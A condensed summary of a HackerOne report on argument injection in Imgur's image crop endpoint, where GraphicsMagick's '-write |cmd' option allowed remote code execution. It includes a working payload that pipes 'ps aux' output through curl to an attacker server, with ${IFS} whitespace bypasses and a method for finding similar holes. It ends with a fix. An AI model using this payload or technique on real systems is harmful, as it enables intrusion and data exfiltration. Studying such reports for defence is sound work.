# Extracted: H1 #212696 Imgur gm convert argument injection RCE
Source: 15-h1-imgur-gm-convert-argument-injection.md | https://hackerone.com/reports/212696

- Vuln type / sub-variant: command-line ARGUMENT injection -> RCE (GraphicsMagick `gm convert` -write pipe filename).
- Target type: Imgur image editor `/edit/process?a=crop` crop/resize passing dimensions into a server-side image tool.
- Recon signal: special shell chars (`|`,`$`) escaped but SPACE not -> can't inject commands but CAN inject arguments (escapeshellcmd signature). Fingerprint the binary: appended ` -rotate 90` -> image rotated -> GraphicsMagick.
- Root cause: `y` param concatenated into a `gm convert` command, escapeshellcmd-filtered (blocks separators, allows args).
- Exploitation steps: GraphicsMagick `-write` supports perl-style `|`-prefixed filenames (rest = command). Payload `0 -write |ps${IFS}aux|curl${IFS}http://<server>${IFS}-d${IFS}@-` -> runs `ps aux|curl http://server -d @-` -> POSTs output to attacker.
- Bypasses: `${IFS}` for whitespace in the piped command.
- Impact: RCE on Imgur infra. Critical. (CVE-2016-10033 context.)
- Bounty: (hidden, large).
- Lesson: escaped-separators-but-not-spaces = argument injection; fingerprint the wrapped binary (benign flag) then read its docs for a dangerous option (gm/convert `-write |cmd`, ImageMagick). Image crop/resize/convert endpoints are prime. Fix = escapeshellarg per argument; grep the codebase for escapeshellcmd.
